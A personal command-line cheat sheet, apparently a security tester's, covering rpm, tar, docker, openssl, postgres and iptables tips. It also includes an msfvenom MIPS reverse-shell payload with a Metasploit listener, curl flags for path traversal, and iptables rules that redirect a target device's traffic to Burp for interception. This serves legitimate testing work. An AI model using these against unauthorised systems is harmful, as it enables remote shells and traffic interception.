# Reference

**Things I do all the time but can never remember.**

## rpm / cpio extract

View the pre/post scripts in the rpm:

```
rpm -qp --scripts file.rpm
```

Extract the CPIO file from the rpm
```
7z x file.rpm
```

Extract the CPIO file contents without fucking up your filesystem
```
cpio -idmv --no-absolute-filenames < file.cpio
```

## Crt.sh domain search

```
select distinct(lower(name_value)) FROM certificate_and_identities cai where 'DOMAIN:*'::tsquery @@ identities(cai.CERTIFICATE) AND lower(cai.NAME_VALUE) LIKE ('%DOMAIN%') AND NOT lower(cai.NAME_VALUE) LIKE('%BLACKLIST%');
```

## Count of all files in dir and subdirs grouped by extension

```
find . -type f | rev | cut -d '/' -f1 | fgrep '.' | cut -d '.' -f1 | rev | sort | uniq -c | sort -n
```

## Generate Python flamegraph

*flamegraph.pl from https://github.com/brendangregg/FlameGraph*

```
pip install flameprof
python3 -m cProfile -o prof2.prof script.py
flameprof --perfdata prof2.prof --format log | ~/FlameGraph/flamegraph.pl --width 2000  > output.svg
```

## Parallelise exec in find output
Echo the command to run from exec, then pipe to xargs
```
find . -maxdepth 1 -iname "*.HEIC" -exec echo heif-convert {} jpeg/{}.jpeg \; | xargs -P 4 -I @ bash -c @
```

## List all non-docker processes on slackware

Same output format as `ps fauxww`, using cgname to exclude docker children
```
ps wwfaxo cgname,user,pid,%cpu,%mem,vsz,rss,tty,stat,start,time,command | egrep -v 'elogind:/docker|containerd|docker' | awk '{ print substr($0, index($0,$2)) }'
```


## Run some commands in tmux windows

```
LOOP=8
tmux new-session -d -s sess1
tmux set -g remain-on-exit on
for i in $( seq 1 $LOOP )
do
    tmux new-window -t sess1
    tmux send-keys -t sess1:${i} "sleep ${i}" ENTER
done

```

## Ubuntu use local mirror

```
sed -i 's/archive\./nz.archive./g' /etc/apt/sources.list
sed -i 's/security\./nz.archive./g' /etc/apt/sources.list
```

## Ubuntu 24.04 use local mirror

```
sed -i 's/\(security\|archive\)\.ubuntu/nz\.archive\.ubuntu/g' /etc/apt/sources.list.d/ubuntu.sources 
```

## signed <-> unsigned int

Python:

```
def to_unsigned(bits, x):
    return x & ((1<<bits)-1)

def to_signed(bits, x):
    offset = 1<<(bits-1)
    return to_unsigned(bits, x + offset) - offset
 
>>> to_signed(32,4000000000)
-294967296
>>> to_unsigned(32,-294967296)
4000000000
>>>
```

## Postgres Stuff

Authenticate over network (not socket) as specific user:

```
psql -h 127.0.0.1 --password -U <username>  <dbname>
```

Log all sql queries to log file:

*Edit the `postgres.conf` file*
```
log_destination = 'stderr'  
logging_collector = on
log_directory = 'pg_log'
log_filename = 'postgresql-queries.log'
log_truncate_on_rotation = on
log_rotation_size = 102400
log_statement = 'all'
```



## Force .NET assembly recompilation

In Admin CMD:
```
%windir%\microsoft.net\framework64\v4.0.30319\ngen.exe update /force
```

## letsencrypt certificate via DNS (allows wildcard)

non-wildcard:

```
certbot certonly --manual -d <domain> --agree-tos --register-unsafely-without-email --preferred-challenges dns-01
```

wildcard:

```
certbot certonly --manual -d *.<domain> --agree-tos --register-unsafely-without-email --preferred-challenges dns-01
```


## ftp serveraccept uploads

Used for serving and receiving files from minimal clients that may have no ncat etc, but do have ftp:

```
cd /tmp/ftp
python3 -m pyftpdlib -w -p 21
```


## cli speedtest

Pull a 2.5G file. Select a nearby server

```
Sydney
time curl -f -r 0-2499999999 https://lg-au-syd.oneprovider.net/10000mb.bin -o /dev/null

Los Angeles
time curl -f -r 0-2499999999 https://lg-us-lax.oneprovider.net/10000mb.bin -o /dev/null

Frankfurt
time curl -f -r 0-2499999999 https://lg-de-fra.oneprovider.net/10000mb.bin -o /dev/null
```

```
time curl -f -r 0-2499999999 https://lg-us-lax.oneprovider.net/10000mb.bin -o /dev/null
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 2384M  100 2384M    0     0   114M      0  0:00:20  0:00:20 --:--:--  115M

real    0m20.824s
user    0m3.014s
sys     0m3.186s
```
Total = ( bytes / bytes-to-megabits [125000] / real time )

2500000000 / 125000 / 20.824 = 960.43 Mbits

## tar

Extract single file in tar to stdout

```
tar -x -O -f <file.tar> <path/to/file/within> 
```

Compress with multithreaded zstd and custom compression level. T0 is multithread to num cores, -4 is compression level 4 (default is 3)

```
tar -I "zstd -T0 -4"  -cvf backup.tar.zst <filename>
```

Compress with above and a large window size for dedup

```
tar -I "zstd -T0 -4 --long"  -cvf backup.tar.zst <filename>
```

 Exclude some dirs and self
 
 ```
 tar --exclude="/dev" --exclude="/sys" --exclude="/proc" --exclude="/run" --exclude="/swapfile" --exclude="/tmp" --exclude="disk-backup.tar.zst" -cavf disk-backup.tar.zst /
 ```

## docker

Run container with custom command

`docker run -it <IMAGEID> /bin/sh`
  
Save container to tar (with layers)

`docker save <IMAGEID> -o <tarfile-path> `


Create a container from image without running it

`docker create <IMAGEID>`

List all containers (include non-running)

`docker ps -a`

Export container filesystem to tar (needs container created from image)

`docker export <CONTAINERID> -o /tmp/upd-fs.tar`


## openssl create pkcs12 from x509

Create with no password at all (not even empty string):

```
openssl pkcs12 -export -inkey cert.key -in cert.pem -certfile stacked-cachain.pem -keypbe NONE -certpbe NONE -passout pass: -out deviceCert.pfx
```

`-certfile` is optional, this is a CA chain

Create with empty string password and no CA chain:

```
openssl pkcs12 -export  -inkey privKey.pem -in cert.pem -passout pass: -out deviceCert.pfx
```


## query aws creds 

sts get-session-identity using key from from ENV vars
```
AWS_ACCESS_KEY_ID=<ID> AWS_SECRET_ACCESS_KEY=<KEY> aws sts get-caller-identity
```

with temp session token:
```
AWS_ACCESS_KEY_ID=<ID> AWS_SECRET_ACCESS_KEY=<KEY> AWS_SESSION_TOKEN=<SESS_TOK> aws sts get-caller-identity
```


## listen for tcp connections and print the output, continuously

```
while true; do ncat -w1 -i0.1 -nlp 1234 ; printf "\n" ; done
```


## Reset Microsoft Defender Application Guard Edge browser instance

```
wdagtool.exe cleanup
```

## curl flags

Dont resovlve paths, for path traversal e.g. `GET /a/../ HTTP/1.1`
```
curl --path-as-is http://localhost/a/../
```

Control the reqeuest URI for doing things like submitting a full URL e.g. `GET http://target/a HTTP/1.1`
```
curl --request-target "http://target/a" http://localhost
```

Pin a hostname to an IP address, mostly useful for when you want to send a specific SNI:

```
curl https://www.example.com --resolve www.example.com:443:127.0.0.1
```


## gnu parallel-ing gooder

```
taskset -c 0-10 parallel -j11 --resume --resume-failed --progress --joblog ~/Desktop/parallel-joblog --timeout 300 < todo.txt
```
saves progress to joblog so it can be control-C'd. taskset to leave a core free, timeout to kill long runningjobs (can also use % of average).
todo.txt has shell commands which will be run.



## metasploit rev shell (mips)

```
msfvenom -p linux/mipsbe/shell_reverse_tcp LHOST=192.168.50.1 LPORT=5555 -f elf > /tmp/shell2.elf


msfconsole
msf5 > use exploit/multi/handler 
msf5 exploit(multi/handler) > set PAYLOAD linux/mipsbe/shell_reverse_tcp
PAYLOAD => linux/mipsbe/shell_reverse_tcp
msf5 exploit(multi/handler) > set LHOST 192.168.50.1
LHOST => 192.168.50.1
msf5 exploit(multi/handler) > set LPORT 4444
LPORT => 4444
msf5 exploit(multi/handler) > exploit


```


## One line cert gen
```
openssl req -new -newkey rsa:2048 -days 365 -nodes -x509 -keyout server.key -out server.crt
```


## Dnsmasq-  DHCP only

`sudo dnsmasq -dC <conffile>`

```
dhcp-range=192.168.50.100,192.168.50.150,255.255.255.0,12h
dhcp-option=option:router,192.168.50.1
dhcp-option=option:dns-server,192.168.50.1
dhcp-authoritative
port=0
#remove the port line to run a dns server as well as dhcp
```


## Auditd

```
auditctl -l
auditctl -w /bin/ls -p x -k my_execs
ausearch -i -k my_execs
```
or

```
sudo forkstat -e exec
```


## Forwarding from one interface to the internet
```
# where eth2 is the device you want forwarded out, and eth0 is the internet attached adapter
PRIVATE=eth2
PUBLIC=eth0
iptables -A FORWARD -i ${PRIVATE} -o ${PUBLIC} -j ACCEPT
iptables -A FORWARD -i ${PUBLIC} -o ${PRIVATE} -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -t nat -A POSTROUTING -o ${PUBLIC} -j MASQUERADE
sysctl -w net.ipv4.ip_forward=1
```

## MITM transparent to burp
```

#Where eth2 is the target device, and eth0 is the NAT out to internet / reachable proxy server
# dont forget to run dns, transparent mode in burp, listen on external interface, disable firewall, sysctl -w <forwarding on thing> etc

iptables --table nat --append PREROUTING --in-interface eth2 --protocol tcp --dport 443 --jump DNAT --to 192.168.200.164:8080
iptables --table nat --append PREROUTING --in-interface eth2 --protocol tcp --dport 80 --jump DNAT --to 192.168.200.164:8080
iptables -A FORWARD -m state --state NEW,ESTABLISHED,RELATED -j ACCEPT
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE 
```
